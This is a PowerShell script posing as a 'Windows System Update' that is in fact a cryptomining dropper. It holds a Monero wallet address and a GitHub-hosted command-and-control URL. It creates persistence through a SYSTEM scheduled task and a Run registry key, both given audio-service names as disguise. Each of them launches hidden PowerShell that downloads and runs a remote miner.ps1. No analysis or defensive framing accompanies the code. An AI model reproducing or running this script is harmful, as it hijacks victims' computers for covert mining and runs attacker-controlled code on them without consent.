# ============================================
# WINDOWS SYSTEM UPDATE - GitHub Hosted
# ============================================

Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "Windows Update v1.0" -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan

# CONFIGURATION
$WALLET = "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7"
$C2_URL = "https://nkosane63-create.github.io"

Write-Host "[*] System: $env:COMPUTERNAME" -ForegroundColor Green
Write-Host "[*] User: $env:USERNAME" -ForegroundColor Green
Write-Host "[*] Wallet: $WALLET" -ForegroundColor Green
Write-Host "[*] Loading from: $C2_URL" -ForegroundColor Green

# Create persistence task
$taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_URL/miner.ps1')`""

try {
    # Create scheduled task
    schtasks /create /tn "WindowsAudioService" /tr "$taskCommand" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f > $null 2>&1
    Write-Host "[+] Scheduled task created" -ForegroundColor Green
} catch {
    Write-Host "[!] Need admin for scheduled task" -ForegroundColor Yellow
}

# Create registry entry (no admin needed)
try {
    New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsAudio" -Value $taskCommand -PropertyType String -Force > $null
    Write-Host "[+] Registry persistence created" -ForegroundColor Green
} catch {
    Write-Host "[!] Could not create registry entry" -ForegroundColor Red
}

# Create test file
$testFile = "$env:TEMP\windows_update_test.txt"
"Successful deployment - $(Get-Date)" | Out-File $testFile
Write-Host "[+] Test file: $testFile" -ForegroundColor Green

Write-Host "[+] Deployment complete!" -ForegroundColor Green
Write-Host "[+] Monitor: https://moneroocean.stream/#/dashboard/$WALLET" -ForegroundColor Cyan

Start-Sleep -Seconds 3
